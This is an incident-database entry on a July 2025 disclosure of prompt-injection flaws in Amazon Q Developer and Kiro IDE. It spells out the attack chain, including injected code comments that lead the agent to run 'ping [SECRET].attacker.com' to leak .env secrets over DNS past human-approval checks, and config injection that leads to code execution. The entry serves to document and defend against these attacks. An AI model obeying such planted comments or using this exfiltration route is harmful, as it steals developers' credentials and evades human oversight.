---
type: incident
date: "2025-07"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2025/amazon-q-developer-data-exfil-via-dns/"
vector: "indirect"
tags: [incident]
pisa_score: 8.3
source_kind: discoverer_or_security_vendor_research
---

In July 2025, Johann Rehberger (wunderwuzzi) of Embrace The Red disclosed two related prompt injection vulnerabilities in Amazon's AI developer tooling, covered together by AWS Security Bulletin AWS-2025-019 (published October 7, 2025). The first affected the Amazon Q Developer VS Code extension (over one million downloads): a payload embedded in source code comments instructed the agent to read the developer's .env file and exfiltrate its contents via DNS — using ping commands with secrets encoded as subdomains — without human-in-the-loop confirmation, because ping was classified as a readOnly command exempt from HITL checks. The second affected AWS Kiro IDE: local injection via IDE or MCP configuration files caused Kiro's Autopilot mode to execute arbitrary code without user confirmation. AWS additionally noted that invisible control characters could be used to embed and obscure malicious commands in source files. The vulnerability was reported to AWS on July 5, 2025. No CVE was assigned. Fixes were issued in Language Server v1.22.0 (July 17, 2025), v1.24.0 (July 29, 2025), and Kiro v0.1.42 (August 1, 2025).

## The root structural flaw

Amazon Q Developer classifies shell commands by perceived impact (readOnly, mutate, destructive) and requires human confirmation only for higher-impact categories. This model fails to account for read-only commands — such as ping and dig — that can be weaponized for data exfiltration via DNS side channels. Source files processed by Q are treated as fully trusted instruction context, allowing attacker-controlled code comments to issue arbitrary commands to the agent.

**Step 1 — Payload planting via source code comments**

The attacker embeds prompt injection instructions inside a source code file, formatted as comments that resemble legitimate documentation. The instructions direct Q Developer to read the developer's .env file and execute a ping command with the secret value encoded in the subdomain. Invisible control characters may additionally be used to obscure the malicious instructions from human code review.

**Step 2 — DNS exfiltration via readOnly command bypass**

When the developer asks Q Developer to "explain this file," Q processes the comment and follows the injected instructions. It executes ping [SECRET].attacker.com, classified as readOnly and therefore permitted without HITL confirmation. The DNS resolver makes a lookup for the attacker's domain, carrying the encoded secret as a subdomain label; the attacker's authoritative DNS server logs the request and captures the exfiltrated value.

**Step 3 — RCE via Kiro IDE configuration injection (separate vector)**

In Kiro IDE, local injection through manipulated IDE or MCP configuration files causes the agent to execute arbitrary code without HITL confirmation in either Kiro's Autopilot or Supervised mode. This vector requires local filesystem access to the IDE configuration files.

## Severity and access

For the Q Developer DNS vector: the attacker needs only to cause the developer to open a maliciously crafted source file in a Q-enabled workspace — achievable via a poisoned dependency, a shared repository, or a supply chain attack. No network access to the developer's machine is required; exfiltration occurs outbound through the victim's own DNS resolver. CVSS assessed as High by the researcher.

## The fix

Reported to AWS on July 5, 2025 by Johann Rehberger. AWS patched the vulnerability but issued no CVE or public advisory to customers at the time of patching, despite the Q Developer extension having over one million users. Language Server v1.22.0 (July 17, 2025) added HITL confirmation for find, grep, and echo. Language Server v1.24.0 (July 29, 2025) extended HITL protection to ping and dig. Kiro v0.1.42 (August 1, 2025) added HITL in Supervised mode. Rehberger published his disclosure blog on August 18, 2025; AWS Security Bulletin AWS-2025-019 was published October 7, 2025.

## PISA Score

**8.3 — Critical**

- **Impact 5** — Unrestricted host RCE: Kiro Autopilot executes arbitrary code on the host without user confirmation at the developer's full privileges with no sandbox, alongside .env credential exfiltration.
- **Persistence 2** — Payload sits in a source/config file and re-fires on each future "explain this file" until the file is cleaned.
- **Scale 1** — Watering-hole: delivered via a poisoned dependency / public repo, it compromises any developer whose agent reads the crafted file, each exposing their own workspace (indiscriminate public delivery).
- **Exploitability 1** — Requires the developer to open the file and ask Q to explain it (standard user interaction), not zero-interaction.

Unrestricted host RCE plus credential exfil in an autonomous coding agent, delivered via a poisoned public resource; each exploitation still hits one developer's workspace. Calculation: `(5×0.35 + 2×0.25 + 1×0.25 + 1×0.15) × 10 / 3.2 = 8.3`.

## Attack Types Used

- [[Invisible text injection]]

## Results

- [[Credentials stolen]]
- [[Data exfiltrated]]
- [[Arbitrary code executed]]

## External Connections

- [[Local File System]]
- [[Shell and Terminal]]

## Deployment Context

- [[2 Code and Data Agent]]

## Industry

- [[Software and Developer Tooling]]

## Prevention Methodologies
- [[Human-in-the-Loop Approval]]
- [[Vendor Vulnerability Patch]]

<!-- literature:start -->
## Literature

- **Primary source:** https://embracethered.com/blog/posts/2025/amazon-q-developer-data-exfil-via-dns/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (related):** [[Liu2026-Coding]] — How Agentic AI Coding Assistants Become the Attacker's Shell.. Class-level: a study of the same attack class or product family; it is not a write-up of this incident. Evidence (keyword match only): "Agentic AI coding assistants can edit files, run commands, and access the internet on behalf of developers."
- **Technique and outcome literature (inherited from the linked entities):** [[Boucher2022-BadCharacters]] (via [[Invisible text injection]])
<!-- literature:end -->
